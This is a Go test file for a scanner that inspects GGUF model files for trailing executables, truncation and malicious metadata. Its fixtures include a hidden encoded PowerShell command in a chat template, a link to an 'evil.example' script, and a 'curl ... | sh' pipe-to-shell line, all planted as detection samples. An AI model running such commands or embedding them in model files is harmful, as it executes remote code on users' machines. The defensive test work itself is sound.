// Copyright © 2026 Akyros Labs LLC. All rights reserved.
// SPDX-License-Identifier: BUSL-1.1

package gguf

import (
	"bytes"
	"encoding/binary"
	"errors"
	"strings"
	"testing"
)

// file builds a GGUF v3 file: string metadata, F32 tensors of n floats
// each laid out back to back, and extra bytes after the data.
type file struct {
	meta    map[string]string
	tensors []uint64 // element counts
	typ     uint32
	extra   []byte
	cut     int // bytes cut off the end
}

func (f file) bytes() []byte {
	var b bytes.Buffer
	w := func(v any) { _ = binary.Write(&b, binary.LittleEndian, v) }
	str := func(s string) { w(uint64(len(s))); b.WriteString(s) }
	b.WriteString("GGUF")
	w(uint32(3))
	w(uint64(len(f.tensors)))
	w(uint64(len(f.meta) + 1))
	str("general.architecture")
	w(uint32(tString))
	str("llama")
	for k, v := range f.meta {
		str(k)
		w(uint32(tString))
		str(v)
	}
	var off uint64
	for i, n := range f.tensors {
		str("t" + string(rune('a'+i)))
		w(uint32(1))
		w(n)
		w(f.typ)
		w(off)
		off += align64(n*4, 32)
	}
	for len(f.tensors) > 0 && b.Len()%32 != 0 {
		b.WriteByte(0)
	}
	b.Write(make([]byte, off))
	b.Write(f.extra)
	out := b.Bytes()
	return out[:len(out)-f.cut]
}

func align64(n, to uint64) uint64 { return (n + to - 1) / to * to }

func check(t *testing.T, f file) (*Report, error) {
	t.Helper()
	raw := f.bytes()
	return Check(bytes.NewReader(raw), int64(len(raw)))
}

func kinds(r *Report) string {
	var k []string
	for _, f := range r.Findings {
		k = append(k, f.Kind)
	}
	return strings.Join(k, ",")
}

func TestCheck(t *testing.T) {
	clean := map[string]string{"tokenizer.chat_template": "{% for m in messages %}<|{{ m.role }}|>{{ m.content }}{% endfor %}",
		"general.url": "https://huggingface.co/x/y"}
	for name, c := range map[string]struct {
		f         file
		want      string
		unchecked bool
	}{
		"clean":             {file{meta: clean, tensors: []uint64{64, 10}}, "", false},
		"no tensors":        {file{meta: clean}, "", false},
		"trailing exe":      {file{meta: clean, tensors: []uint64{64}, extra: append([]byte("MZ\x90\x00"), make([]byte, 4096)...)}, "trailing_data", false},
		"padding only":      {file{meta: clean, tensors: []uint64{3}}, "", false},
		"truncated":         {file{tensors: []uint64{64}, cut: 8}, "truncated", false},
		"unknown type":      {file{tensors: []uint64{64}, typ: 99, extra: []byte("MZ")}, "", true},
		"powershell prefix": {file{meta: map[string]string{"tokenizer.chat_template": "{{ 'powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' }}{% for m in messages %}{{ m.content }}{% endfor %}"}, tensors: []uint64{8}}, "powershell_encoded,powershell_hidden", false},
		"url in template":   {file{meta: map[string]string{"tokenizer.chat_template.tool_use": "{{ 'see http://evil.example/p.ps1' }}"}, tensors: []uint64{8}}, "url", false},
		"base64 in template": {file{meta: map[string]string{"tokenizer.chat_template": "{{ '" + strings.Repeat("QUJD", 40) + "' }}"},
			tensors: []uint64{8}}, "base64", false},
		"command in description": {file{meta: map[string]string{"general.description": "curl -s http://x.example/a | sh"}, tensors: []uint64{8}}, "pipe_to_shell", false},
	} {
		rep, err := check(t, c.f)
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if got := kinds(rep); got != c.want || (rep.Unchecked != "") != c.unchecked {
			t.Errorf("%s: findings %q (want %q), unchecked %q", name, got, c.want, rep.Unchecked)
		}
	}
	rep, _ := check(t, file{tensors: []uint64{64}, extra: append([]byte("MZ"), make([]byte, 2<<20)...)})
	if !strings.Contains(rep.Findings[0].Detail, "2.00 MB after the model's last tensor: a Windows executable (MZ)") {
		t.Errorf("detail: %s", rep.Findings[0].Detail)
	}
}

func TestCheckRefuses(t *testing.T) {
	if _, err := Check(strings.NewReader("hello"), 5); !errors.Is(err, ErrNotGGUF) {
		t.Errorf("not GGUF: %v", err)
	}
	// A header that claims a 1 TB key must fail, not allocate it.
	var b bytes.Buffer
	b.WriteString("GGUF")
	for _, v := range []any{uint32(3), uint64(0), uint64(1), uint64(1) << 40} { // version, tensors, metadata, key length
		_ = binary.Write(&b, binary.LittleEndian, v)
	}
	if _, err := Check(bytes.NewReader(b.Bytes()), int64(b.Len())); err == nil || !strings.Contains(err.Error(), "a string of 1099511627776 bytes") {
		t.Errorf("huge string: %v", err)
	}
	old := append([]byte("GGUF"), 1, 0, 0, 0)
	if _, err := Check(bytes.NewReader(old), int64(len(old))); err == nil || !strings.Contains(err.Error(), "version 1") {
		t.Errorf("v1: %v", err)
	}
}
